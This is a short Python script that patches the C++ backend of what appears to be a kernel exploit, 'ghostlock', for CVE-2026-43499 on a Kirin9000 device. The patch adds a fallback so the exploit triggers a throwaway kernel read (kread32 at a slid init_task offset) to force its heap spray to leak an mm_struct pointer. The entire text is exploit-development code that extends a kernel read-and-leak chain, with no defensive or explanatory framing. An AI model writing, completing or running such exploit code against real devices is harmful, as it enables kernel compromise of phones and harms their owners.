#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Bootstrap the mm leak: the spray that fills last_mm_struct runs inside the
first write of the stage, so trigger one throwaway read first."""
import io

P = r'E:\Kirin9000-43499\ghostlock-app\src\core\session\backend\cve_2026_43499_backend.cpp'
s = io.open(P, encoding='utf-8').read()

OLD = '                const uintptr_t mm = session.heap.current.last_mm_struct;'
NEW = '''                uintptr_t mm = session.heap.current.last_mm_struct;
                if (mm == 0) {
                    /* The mm leak happens inside the first write of the stage,
                     * so trigger one throwaway read before reading it. */
                    (void) kread32(ghostlock::profile::slide_init_task() + 0x540);
                    mm = session.heap.current.last_mm_struct;
                }'''
assert OLD in s
s = s.replace(OLD, NEW, 1)
io.open(P, 'w', encoding='utf-8', newline='\n').write(s)
print('mm bootstrap added')
